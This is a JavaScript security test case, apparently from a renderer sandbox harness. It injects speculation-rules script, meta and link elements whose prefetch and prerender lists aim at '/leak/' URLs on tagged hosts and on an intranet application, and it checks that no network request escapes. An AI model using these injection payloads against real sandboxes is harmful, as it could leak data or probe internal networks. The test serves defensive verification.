/*
 * Drishti Elements
 *
 * Copyright (c) 2026 Ashutosh Sinha <ajsinha@gmail.com>.
 * All rights reserved.
 *
 * PROPRIETARY.
 *
 * This file is the proprietary property of Ashutosh Sinha.
 * Copying, use, modification or distribution of this file, via any medium,
 * is not permitted except with the express prior written permission of the
 * copyright holder.
 *
 * See the LICENSE file in the root of this repository.
 */
// @case: W01-worker-network
// @case: G05-speculation-through-tree
// @family: worker
// @class: blocking
// @attack: speculation rules through the tree (a script element of type speculationrules with prefetch and prerender lists, inline JSON as a text child), a meta element naming a speculation-rules address, and a link element with a speculation-rules header value as an attribute; aimed at tagged host names and at another intranet application (the renderer runs in non-ending mode so every attempt is made)
// @expect: no-net; audit-clean
// @wait: 6000
// @query: strict=0&fuzz=1
(async () => {
const TAG = "__TAG__", P = __PORT__, DOM = "__DOM__", PAGE = "__PAGE__", SBX = "__SBX__";
const W = (what, ok, detail) => postMessage({ t: "witness", what, ok: ok === true, detail: String(detail === undefined ? "" : detail).slice(0, 200) });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const tryit = async (what, fn) => { try { const r = await fn(); W(what, r === true, r); } catch (e) { W(what, false, (e && e.name) || e); } };
const done = () => W("done", false);
const N = (k) => `${k}-${TAG}.${DOM}`;
const T = (k, port = P + 1, scheme = "https") => `${scheme}://${N(k)}:${port}/leak/${k}?tag=${TAG}`;
if (self.drishti) { drishti.ready(); }
let pseq = 0; const acks = new Map();
self.addEventListener("message", (e) => { const m = e.data || {}; if (m.t === "patch-result" && acks.has(m.seq)) { acks.get(m.seq)(m.refused); acks.delete(m.seq); } });
const patch = (ops) => new Promise((res) => { const seq = ++pseq; acks.set(seq, res); postMessage({ t: "patch", seq, ops }); setTimeout(() => { if (acks.has(seq)) { acks.delete(seq); res(null); } }, 3000); });
let id = 100, hostile = 0, hostileAccepted = 0;
const node = async (label, tag, attrs, text) => {
  const nid = ++id, ops = [["c", nid, tag]];
  for (const [k, v] of Object.entries(attrs)) { ops.push(["a", nid, k, v]); }
  if (text !== undefined) { ops.push(["t", nid + 5000, text], ["i", nid, nid + 5000, 0]); }
  ops.push(["i", 1, nid, 0]);
  hostile++;
  const r = await patch(ops);
  if (r && r.length < ops.length) { hostileAccepted++; W("hostile op accepted: " + label, true, JSON.stringify(r)); }
};
await patch([["c", 1, "div"], ["i", 0, 1, 0]]);
const rules = (kind) => JSON.stringify({ [kind]: [{ source: "list", urls: [T("g05-" + kind), `https://${N("intranet")}:${P + 1}/leak/g05-${kind}-intranet?tag=${TAG}`] }] });
for (const kind of ["prefetch", "prerender"]) {
  await node("speculationrules " + kind, "script", { type: "speculationrules" }, rules(kind));
  await node("speculationrules " + kind + " (letter case)", "SCRIPT", { TYPE: "SpeculationRules" }, rules(kind));
}
await node("meta speculation-rules", "meta", { "http-equiv": "Speculation-Rules", content: `"${T("g05-meta-rules")}"` });
await node("link with header value", "link", { rel: "speculationrules", href: T("g05-link-rules") });
await node("div with a rules attribute", "div", { "speculation-rules": T("g05-div-rules"), "data-rules": T("g05-data-rules") });
postMessage({ t: "harness", kind: "g05", data: { hostile, hostileAccepted } });
await sleep(2500); done();
})();
